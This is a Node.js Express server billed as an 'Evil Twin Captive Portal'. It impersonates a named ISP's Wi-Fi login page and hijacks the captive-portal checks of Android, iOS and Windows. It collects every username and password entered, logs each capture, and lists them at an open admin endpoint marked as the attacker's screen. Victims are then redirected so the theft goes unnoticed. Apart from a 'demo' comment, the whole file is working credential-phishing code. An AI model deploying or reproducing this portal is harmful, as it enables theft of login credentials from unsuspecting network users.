const express = require('express');
const bodyParser = require('body-parser');
const path = require('path');

const app = express();
app.use(bodyParser.urlencoded({ extended: true }));
app.use(bodyParser.json());
app.use(express.static(path.join(__dirname, 'public')));

// Store captured credentials (in-memory for demo)
const credentials = [];

// Capture credentials from login form
app.post('/login', (req, res) => {
  const userId = req.body.userId || req.body.username;
  const password = req.body.password || '';
  const timestamp = new Date().toISOString();

  if (userId) {
    credentials.push({ username: userId, password, timestamp });
    console.log(`\n[CAPTURED] ${userId}:**** @ ${timestamp}`);
    console.log(`Total captured: ${credentials.length}\n`);
  }

  // Redirect to success URL (Pronto style)
  res.redirect(302, 'http://phc.prontonetworks.com/cgi-bin/authlogin?URI=http://example.com');
});

// Admin endpoint - view captured credentials (attacker's screen)
app.get('/admin/credentials', (req, res) => {
  res.json(credentials);
});

// Login URL (Pronto style)
const LOGIN_URL = 'http://phc.prontonetworks.com/cgi-bin/authlogin?URI=http://detectportal.brave-http-only.com/';

// Pronto auth path - serve login or success based on URI param
app.get('/cgi-bin/authlogin', (req, res) => {
  const uri = (req.query.URI || '').toLowerCase();
  if (uri.includes('example.com')) {
    res.sendFile(path.join(__dirname, 'public', 'success.html'));
  } else {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
  }
});

// Captive portal detection - redirect to Pronto login URL
app.get('/generate_204', (req, res) => { res.redirect(302, LOGIN_URL); });        // Android
app.get('/hotspot-detect.html', (req, res) => { res.redirect(302, LOGIN_URL); });  // iOS (captive.apple.com)
app.get('/redirect', (req, res) => { res.redirect(302, LOGIN_URL); });             // Windows (msftconnecttest.com)

// All other GET requests - redirect to Pronto login URL
app.get('*', (req, res) => {
  res.redirect(302, LOGIN_URL);
});

// Use port 80 for captive portal (requires admin). Set PORT=8080 for testing.
const PORT = process.env.PORT || 80;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`\n========================================`);
  console.log(`  Evil Twin Captive Portal Running`);
  console.log(`  Port: ${PORT}`);
  console.log(`  Login: http://localhost:${PORT}`);
  console.log(`  Admin: http://localhost:${PORT}/admin/credentials`);
  console.log(`========================================\n`);
});
